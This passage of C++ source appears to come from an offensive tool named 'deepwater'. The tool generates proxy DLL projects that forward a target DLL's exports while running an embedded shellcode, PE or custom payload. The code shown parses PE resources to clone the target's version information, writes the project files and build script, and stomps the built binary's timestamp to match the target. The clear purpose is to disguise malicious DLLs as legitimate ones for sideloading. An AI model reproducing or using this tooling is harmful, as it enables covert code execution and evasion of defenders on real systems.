    const size_t pad = (4 - (vr.bytes.size() % 4)) % 4;
    zeros(pad);
    return out;
}

// ---------------------------------------------------------------------------
// RT_VERSION extraction — in-house resource walker (PE spec, 3 levels:
// type -> name/id -> language -> IMAGE_RESOURCE_DATA_ENTRY)
// ---------------------------------------------------------------------------

VersionResource extract_version_resource(const PeImage& img) {
    VersionResource vr;
    if (img.resource_dir.rva == 0) {
        vr.error = "image has no resource directory";
        return vr;
    }
    const auto root = img.rva_to_offset(img.resource_dir.rva);
    if (!root) {
        vr.error = "resource directory RVA unresolvable";
        return vr;
    }

    auto read_dir_header = [&](size_t off, uint16_t& n_named, uint16_t& n_id) -> bool {
        return rd(img.bytes, off + 12, n_named) && rd(img.bytes, off + 14, n_id);
    };
    // entry: 8 bytes (u32 id/name, u32 offset); bit31 of offset = subdirectory,
    // offsets are relative to the resource directory root.
    auto read_entry = [&](size_t dir_off, size_t idx, uint32_t& id, uint32_t& off) -> bool {
        return rd(img.bytes, dir_off + 16 + idx * 8, id) &&
               rd(img.bytes, dir_off + 16 + idx * 8 + 4, off);
    };

    uint16_t n_named = 0, n_id = 0;
    if (!read_dir_header(*root, n_named, n_id)) {
        vr.error = "resource directory truncated";
        return vr;
    }
    if (static_cast<size_t>(n_named) + n_id > 4096) {
        vr.error = "resource directory counts out of range";
        return vr;
    }

    // level 1: find RT_VERSION among the id-typed entries
    size_t lvl2_rel = 0;
    bool have_lvl2 = false;
    for (uint16_t i = 0; i < n_id && !have_lvl2; ++i) {
        uint32_t id = 0, off = 0;
        if (!read_entry(*root, static_cast<size_t>(n_named) + i, id, off)) {
            vr.error = "resource entry truncated";
            return vr;
        }
        if (id == kRtVersion && (off & 0x80000000u) != 0) {
            lvl2_rel = off & 0x7FFFFFFFu;
            have_lvl2 = true;
        }
    }
    if (!have_lvl2) {
        vr.error = "RT_VERSION (16) not present";
        return vr;
    }
    const size_t lvl2 = *root + lvl2_rel;
    if (!read_dir_header(lvl2, n_named, n_id)) {
        vr.error = "RT_VERSION directory truncated";
        return vr;
    }
    const size_t lvl2_count = static_cast<size_t>(n_named) + n_id;
    if (lvl2_count == 0 || lvl2_count > 4096) {
        vr.error = "RT_VERSION directory empty or out of range";
        return vr;
    }

    // level 2: prefer id 1, else the first entry
    size_t lvl3_rel = 0;
    bool have_lvl3 = false;
    uint32_t chosen_id = 0;
    for (size_t i = 0; i < lvl2_count; ++i) {
        uint32_t id = 0, off = 0;
        if (!read_entry(lvl2, i, id, off)) {
            vr.error = "RT_VERSION name entry truncated";
            return vr;
        }
        if ((off & 0x80000000u) == 0) continue;  // data where a dir belongs
        if (!have_lvl3 || (id & 0x80000000u) == 0) {  // prefer id-typed over named
            lvl3_rel = off & 0x7FFFFFFFu;
            chosen_id = id;
            have_lvl3 = true;
            if ((id & 0x80000000u) == 0 && id == 1) break;
        }
    }
    if (!have_lvl3) {
        vr.error = "RT_VERSION has no language subdirectory";
        return vr;
    }
    const size_t lvl3 = *root + lvl3_rel;
    if (!read_dir_header(lvl3, n_named, n_id)) {
        vr.error = "language directory truncated";
        return vr;
    }
    const size_t lvl3_count = static_cast<size_t>(n_named) + n_id;
    if (lvl3_count == 0 || lvl3_count > 4096) {
        vr.error = "language directory empty or out of range";
        return vr;
    }

    // level 3: prefer en-US, else the first language with a sane data entry
    size_t chosen = 0;
    bool found_lang = false;
    uint16_t lang = 0;
    for (size_t i = 0; i < lvl3_count; ++i) {
        uint32_t id = 0, off = 0;
        if (!read_entry(lvl3, i, id, off)) {
            vr.error = "language entry truncated";
            return vr;
        }
        if ((off & 0x80000000u) != 0) continue;  // dir where data belongs
        chosen = i;
        lang = static_cast<uint16_t>(id & 0xFFFFu);
        found_lang = true;
        if (lang == kLangEnUs) break;
    }
    if (!found_lang) {
        vr.error = "RT_VERSION has no data entry";
        return vr;
    }

    uint32_t data_rel = 0, data_id = 0;
    if (!read_entry(lvl3, chosen, data_id, data_rel)) {
        vr.error = "data entry truncated";
        return vr;
    }
    const size_t de = *root + (data_rel & 0x7FFFFFFFu);
    uint32_t blob_rva = 0, blob_size = 0;
    if (!rd(img.bytes, de, blob_rva) || !rd(img.bytes, de + 4, blob_size)) {
        vr.error = "IMAGE_RESOURCE_DATA_ENTRY truncated";
        return vr;
    }
    if (blob_size == 0 || blob_size > 1u << 20) {
        vr.error = "version blob size out of range";
        return vr;
    }
    const auto blob_off = img.rva_to_offset(blob_rva);
    if (!blob_off || static_cast<size_t>(*blob_off) + blob_size > img.bytes.size()) {
        vr.error = "version blob unresolvable or out of bounds";
        return vr;
    }

    vr.bytes.assign(img.bytes.begin() + *blob_off,
                    img.bytes.begin() + *blob_off + blob_size);
    vr.language = lang;
    vr.resource_id = (chosen_id & 0x80000000u) ? 0 : chosen_id;
    vr.found = true;
    return vr;
}

// ---------------------------------------------------------------------------
// project on disk
// ---------------------------------------------------------------------------

ProxyProject write_proxy_project(const PeImage& img, const ProxyOptions& opts) {
    ProxyProject p;

    if (!img.valid) { p.error = "invalid target image"; return p; }
    if (opts.out_dir.empty()) { p.error = "output directory not set"; return p; }
    if (opts.out_name.empty()) { p.error = "output file name not set"; return p; }
    if (opts.out_name.find_first_of("\\/:\"<>|") != std::string::npos) {
        p.error = "output name must be a plain file name: " + opts.out_name;
        return p;
    }
    if (img.machine != kMachineX86 && img.machine != kMachineX64) {
        p.error = "unsupported machine for proxy stubs (need x86 or x64)";
        return p;
    }
    if (opts.payload == PayloadKind::Shellcode && opts.shellcode.empty()) {
        p.error = "shellcode payload selected but no bytes given (--shellcode <file>)";
        return p;
    }
    if (opts.payload == PayloadKind::PeFile && opts.pe_payload.empty()) {
        p.error = "PE payload selected but no bytes given (--pe <file>)";
        return p;
    }
    if (opts.payload == PayloadKind::Custom && opts.payload_source.empty()) {
        p.error = "custom payload selected but no source given (--payload-source <file>)";
        return p;
    }
    if (!opts.real_path.empty()) {
        if (opts.real_path.find('"') != std::string::npos) {
            p.error = "--real path contains a quote character";
            return p;
        }
        if (opts.real_path.size() >= kMaxPath) {
            p.error = "--real path exceeds MAX_PATH";
            return p;
        }
    }
    for (const auto& e : img.exports) {
        // empty name = ordinal-only export: never emitted as a .def name
        if (!e.name.empty() && !def_name_ok(e.name)) {
            p.error = "export name cannot be represented in .def: \"" + e.name + "\"";
            return p;
        }
    }

    std::error_code ec;
    const fs::path dir(opts.out_dir);
    fs::create_directories(dir, ec);
    if (!fs::is_directory(dir)) {
        p.error = "cannot create output directory " + opts.out_dir;
        return p;
    }

    p.def_text = emit_def(img, opts);
    p.asm_text = emit_asm(img);
    p.cpp_text = emit_cpp(img, opts);

    auto write_one = [&](const char* name, const std::string& text) -> bool {
        const fs::path fp = dir / name;
        if (!put_file(fp, text, p.error)) return false;
        p.files.push_back(fp.string());
        return true;
    };
    if (!write_one("proxy.def", p.def_text)) return p;
    if (!write_one("proxy_stub.asm", p.asm_text)) return p;
    if (!write_one("proxy.cpp", p.cpp_text)) return p;

    if (opts.payload == PayloadKind::Custom) {
        if (!write_one("payload.inc", opts.payload_source)) return p;
    }

    if (opts.clone_version) {
        const VersionResource vr = extract_version_resource(img);
        if (vr.found) {
            const std::vector<uint8_t> res = emit_res(vr);
            const fs::path fp = dir / "proxy.res";
            if (!put_bytes(fp, res, p.error)) return p;
            p.files.push_back(fp.string());
            p.version_cloned = true;
        } else {
            p.note = "version resource skipped: " + vr.error;
        }
    } else {
        p.note = "version resource skipped: --no-version";
    }

    if (opts.emit_build_bat) {
        if (!write_one("build.bat", emit_build_bat(img, opts))) return p;
    }

    // deepwater.project — the metadata `deepwater build` needs (out name,
    // arch, stomp target), written even with --no-build-bat so a build can
    // still recover the timestamp and never has to parse its own bat file.
    {
        std::string m;
        m += "deepwater=1\n";
        m += "out=" + opts.out_name + "\n";
        m += std::string("arch=") +
             (img.machine == kMachineX86 ? "x86" : "x64") + "\n";
        char tss[16];
        std::snprintf(tss, sizeof tss, "0x%08X", img.timestamp);
        m += std::string("ts=") + tss + "\n";
        m += "payload=" + payload_kind_name(opts.payload) + "\n";
        m += std::string("defer=") + (opts.defer ? "1" : "0") + "\n";
        const std::string tgt = !img.export_module.empty() ? img.export_module
                                                           : opts.out_name;
        if (!tgt.empty()) m += "target=" + tgt + "\n";
        if (!opts.real_path.empty()) m += "real=" + opts.real_path + "\n";
        if (!write_one("deepwater.project", m)) return p;
    }

    p.ok = true;
    return p;
}

// ---------------------------------------------------------------------------
// timestamp stomp
// ---------------------------------------------------------------------------

bool stomp_timestamp(const std::string& path, uint32_t ts, std::string& error) {
    std::FILE* f = nullptr;
    if (fopen_s(&f, path.c_str(), "r+b") != 0 || f == nullptr) {
        error = "cannot open for write: " + path;
        return false;
    }

    auto fail = [&](const char* msg) {
        error = msg;
        std::fclose(f);
        return false;
    };

    uint8_t mz[2] = {0, 0};
    if (std::fread(mz, 1, 2, f) != 2 || mz[0] != 'M' || mz[1] != 'Z') {
        return fail("not an MZ image");
    }
    if (std::fseek(f, 0x3C, SEEK_SET) != 0) return fail("seek failed");
    uint8_t lfanew_b[4];
    if (std::fread(lfanew_b, 1, 4, f) != 4) return fail("truncated DOS header");
    uint32_t lfanew = 0;
    std::memcpy(&lfanew, lfanew_b, 4);
    if (lfanew < 0x40 || lfanew > 0x10000000u) return fail("bad e_lfanew");
    if (std::fseek(f, static_cast<long>(lfanew), SEEK_SET) != 0) return fail("seek failed");

    uint8_t sig[4];
    if (std::fread(sig, 1, 4, f) != 4 || sig[0] != 'P' || sig[1] != 'E' ||
        sig[2] != 0 || sig[3] != 0) {
        return fail("not a PE image");
    }
    // COFF FileHeader starts at PE+4; TimeDateStamp is at header+8 => PE+8
    uint8_t ts_b[4];
    if (std::fread(ts_b, 1, 4, f) != 4) return fail("truncated COFF header");

    const uint32_t stamp = ts;
    uint8_t nb[4];
    std::memcpy(nb, &stamp, 4);
    if (std::fseek(f, static_cast<long>(lfanew) + 8, SEEK_SET) != 0) return fail("seek failed");
    if (std::fwrite(nb, 1, 4, f) != 4) return fail("write failed");
    if (std::fflush(f) != 0) return fail("flush failed");

    // read back
    if (std::fseek(f, static_cast<long>(lfanew) + 8, SEEK_SET) != 0) return fail("seek failed");
    uint8_t rb[4];
    if (std::fread(rb, 1, 4, f) != 4) return fail("read-back failed");
    uint32_t got = 0;
    std::memcpy(&got, rb, 4);
    std::fclose(f);
    if (got != stamp) {
        error = "read-back mismatch after stomp";
        return false;
    }
    error.clear();
    return true;
}

} // namespace deepwater
